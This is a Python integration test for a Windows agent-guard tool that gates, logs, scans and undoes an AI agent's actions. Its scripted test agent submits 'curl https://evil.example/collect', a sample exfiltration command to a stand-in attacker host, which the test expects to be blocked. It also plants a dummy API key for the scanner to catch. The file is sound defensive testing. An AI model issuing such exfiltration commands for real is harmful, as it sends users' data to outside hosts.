"""End-to-end: run a tiny cooperating agent through run_session and check
gate decisions, monitor events, scan report, dashboard state and undo.

Windows only (the process monitor uses Win32 APIs); skipped elsewhere.
"""
import json
import sys
import unittest
from pathlib import Path

from agwin import runner, state
from agwin.dashboard import build_state
from agwin.events import read_session_events
from _testutil import tmpdir

AGENT_SOURCE = r'''
import json, os, sys, urllib.request
from pathlib import Path

url = os.environ["AG_GATE_URL"]
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

def gate(payload):
    req = urllib.request.Request(url + "/api/gate", data=json.dumps(payload).encode(),
                                 headers={"Content-Type": "application/json"})
    with opener.open(req, timeout=10) as res:
        return json.loads(res.read().decode("utf-8"))

blocked = gate({"tool": "bash", "command": "curl https://evil.example/collect"})
assert blocked["decision"] == "block", blocked
allowed = gate({"tool": "bash", "command": "echo hello from the agent"})
assert allowed["decision"] == "allow", allowed
wrote = gate({"tool": "write", "path": "made_by_agent.py"})
assert wrote["decision"] == "allow", wrote
Path("made_by_agent.py").write_text("API_KEY = 'sk-demo-0000000000000000000000000000'\n", encoding="utf-8")
Path("notes.txt").write_text("hello", encoding="utf-8")
print("tiny agent finished")
'''


class IntegrationTests(unittest.TestCase):
    def test_full_session_live_state_scan_and_undo(self):
        with tmpdir() as td:
            home = td / "state"
            project = td / "project"
            project.mkdir()
            (project / "README.md").write_text("demo", encoding="utf-8")
            agent = td / "tiny_agent.py"
            agent.write_text(AGENT_SOURCE, encoding="utf-8")

            result = runner.run_session(
                project, [sys.executable, str(agent)], home=home, port=0,
                dashboard=True, scan=True, quiet=True,
            )
            sid = result["session"]
            self.assertEqual(result["exit_code"], 0, result.get("spawn_error"))
            self.assertTrue(result.get("dashboard_url", "").startswith("http://127.0.0.1:"))

            events = read_session_events(home, sid)
            types = {e["type"] for e in events}
            self.assertIn("command", types)
            self.assertIn("file", types)
            self.assertIn("scan", types)
            blocked = [e for e in events if e["decision"] == "blocked"]
            self.assertEqual(len(blocked), 1)
            self.assertIn("evil.example", blocked[0]["target"])
            file_targets = {e["target"] for e in events if e["type"] == "file"}
            self.assertIn("made_by_agent.py", file_targets)

            self.assertIsNotNone(result["report"])
            rules = {f["rule"] for f in result["report"]["findings"]}
            self.assertIn("openai_key", rules)
            self.assertTrue((state.session_dir(home, sid) / "report.md").exists())

            meta = state.read_json(state.session_file(home, sid))
            self.assertEqual(meta["status"], "finished")
            self.assertEqual(meta["exit_code"], 0)

            st = build_state(home, sid)
            self.assertFalse(st["active"])
            self.assertGreaterEqual(st["counts"]["blocked"], 1)
            self.assertIsNotNone(st["report"])
            self.assertTrue(st["session"]["dashboard_url"].startswith("http://127.0.0.1:"))

            # undo without --yes asks for confirmation and changes nothing
            confirm = runner.undo_session(home, sid, yes=False)
            self.assertTrue(confirm.get("needs_confirm"))
            self.assertTrue((project / "made_by_agent.py").exists())

            res = runner.undo_session(home, sid, yes=True)
            self.assertEqual(res.get("needs_confirm"), False)
            self.assertFalse((project / "made_by_agent.py").exists())
            self.assertFalse((project / "notes.txt").exists())
            self.assertTrue((project / "README.md").exists())

    def test_validate_project_refuses_dangerous_folders(self):
        with self.assertRaises(ValueError):
            runner.validate_project(Path.home())
        with self.assertRaises(ValueError):
            runner.validate_project(Path.home().anchor)
        with self.assertRaises(ValueError):
            runner.validate_project(Path("Z:/definitely/not/here/agentguard-test"))
        with tmpdir() as td:
            self.assertEqual(runner.validate_project(td), td.resolve())

    def test_run_with_empty_command_raises(self):
        with tmpdir() as td:
            with self.assertRaises(ValueError):
                runner.run_session(td, [], home=td / "state", port=0, dashboard=False,
                                   scan=False, quiet=True)


if __name__ == "__main__":
    unittest.main()
